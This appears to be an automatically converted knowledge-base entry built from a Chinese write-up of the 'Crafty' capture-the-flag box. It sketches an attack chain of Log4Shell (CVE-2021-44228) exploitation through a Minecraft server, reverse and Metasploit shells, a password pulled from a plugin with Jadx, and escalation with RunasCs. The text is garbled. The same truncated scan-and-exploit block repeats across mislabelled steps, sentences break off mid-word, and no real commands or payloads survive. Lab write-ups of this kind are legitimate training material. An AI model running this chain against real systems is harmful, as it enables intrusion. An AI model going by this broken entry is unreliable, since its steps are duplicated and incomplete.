---
id: challenge-crafty-55ef89
name: Crafty
description: PORT STATE SERVICE VERSION 80/tcp open http Microsoft IIS httpd 10.0 25565/tcp open minecraft Minecraft 1.16.5 (Protocol: 127, Message: Crafty Server, Users: 0/100) └─$ python3 start.py Enter your username: user123 Enter your password (leave blank for offline mode): Enter server host or host:port (enclose IPv6 addresses in square brackets): {target_ip} Connecting in offline mode... Connected. └─$ python3 poc.py --userip {target_ip} --webport 80 --lport 9999 [!] CVE: CVE-2021-44228 [!] Github repo: https://github.com/kozmer/log4j-shell-poc [+] Exploit java class created success [+] Setting up L
category: misc
triggers: [crafty, general, ctf 11]
tools: [nmap, netcat, python, file, jadx]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-9d1d7fa48f4a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Crafty

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-9d1d7fa48f4a.json` (`TECH-87B3EE842A106A2F`)
**Source validation:** `imported`

## When to use

- Crafty
- general
- CTF 11

## Steps

### 1. nmap 信息搜集

PORT STATE SERVICE VERSION 80/tcp open http Microsoft IIS httpd 10.0 25565/tcp open minecraft Minecraft 1.16.5 (Protocol: 127, Message: Crafty Server, Users: 0/100) └─$ python3 start.py Enter your username: user123 Enter your password (leave blank for offline mode): Enter server host or host:port (enclose IPv6 addresses in square brackets): {target_ip} Connecting in offline mode... Connected. └─$ python3 poc.py --userip {target_ip} --webport 80 --lport 9999 [!] CVE: CVE-2021-44228 [!] Github rep Documented artifact: ## 基于 Minecraft 进行 Log4j 攻击 ### 连接服务器 使用 [ammaraskar/pyCraft - Github](https://github.com/ammaraskar/pyCraft) 与服务器进行连接

**Expected:** ### 构建 Log4j 攻击载荷 使用 [kozmer/log4j-shell-poc - Github](https://github.com/kozmer/log4j-shell-poc) ... ### 发送 Log4j 载荷 ... 在 Log4j 载荷服务器中得到 ... 在监听器中得到 ... ## User - crafty\svc_minecraft ### flag - user ... ### 反弹至 Metasploit 生成载荷 ... 开启 http 投递载荷 ... 下载载荷 ... 启动监听器 ... 执行载荷 ... 收到回连的 shell ... ## Minecraft 插件探测 在 Minecraft 插件目录中发现 ... 将这个文件下载下来 ... ### 提权至 administrator 生成一个新的 meterpreter 载荷 ... 借助 [antonioCoco/RunasCs - Github](https://github.com/antonioCoco/RunasCs) 这个项目 上传文件 ... 启动监听器 ... 以 a

### 2. nmap 信息搜集 (command 2)

PORT STATE SERVICE VERSION 80/tcp open http Microsoft IIS httpd 10.0 25565/tcp open minecraft Minecraft 1.16.5 (Protocol: 127, Message: Crafty Server, Users: 0/100) └─$ python3 start.py Enter your username: user123 Enter your password (leave blank for offline mode): Enter server host or host:port (enclose IPv6 addresses in square brackets): {target_ip} Connecting in offline mode... Connected. └─$ python3 poc.py --userip {target_ip} --webport 80 --lport 9999 [!] CVE: CVE-2021-44228 [!] Github rep Documented artifact: ### 插件逆向分析 使用 Jadx 进行分析 在其中发现一个密码

**Expected:** ### 构建 Log4j 攻击载荷 使用 [kozmer/log4j-shell-poc - Github](https://github.com/kozmer/log4j-shell-poc) ... ### 发送 Log4j 载荷 ... 在 Log4j 载荷服务器中得到 ... 在监听器中得到 ... ## User - crafty\svc_minecraft ### flag - user ... ### 反弹至 Metasploit 生成载荷 ... 开启 http 投递载荷 ... 下载载荷 ... 启动监听器 ... 执行载荷 ... 收到回连的 shell ... ## Minecraft 插件探测 在 Minecraft 插件目录中发现 ... 将这个文件下载下来 ... ### 提权至 administrator 生成一个新的 meterpreter 载荷 ... 借助 [antonioCoco/RunasCs - Github](https://github.com/antonioCoco/RunasCs) 这个项目 上传文件 ... 启动监听器 ... 以 a

### 3. nmap 信息搜集 (command 3)

PORT STATE SERVICE VERSION 80/tcp open http Microsoft IIS httpd 10.0 25565/tcp open minecraft Minecraft 1.16.5 (Protocol: 127, Message: Crafty Server, Users: 0/100) └─$ python3 start.py Enter your username: user123 Enter your password (leave blank for offline mode): Enter server host or host:port (enclose IPv6 addresses in square brackets): {target_ip} Connecting in offline mode... Connected. └─$ python3 poc.py --userip {target_ip} --webport 80 --lport 9999 [!] CVE: CVE-2021-44228 [!] Github rep

**Expected:** ### 构建 Log4j 攻击载荷 使用 [kozmer/log4j-shell-poc - Github](https://github.com/kozmer/log4j-shell-poc) ... ### 发送 Log4j 载荷 ... 在 Log4j 载荷服务器中得到 ... 在监听器中得到 ... ## User - crafty\svc_minecraft ### flag - user ... ### 反弹至 Metasploit 生成载荷 ... 开启 http 投递载荷 ... 下载载荷 ... 启动监听器 ... 执行载荷 ... 收到回连的 shell ... ## Minecraft 插件探测 在 Minecraft 插件目录中发现 ... 将这个文件下载下来 ... ### 提权至 administrator 生成一个新的 meterpreter 载荷 ... 借助 [antonioCoco/RunasCs - Github](https://github.com/antonioCoco/RunasCs) 这个项目 上传文件 ... 启动监听器 ... 以 a

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
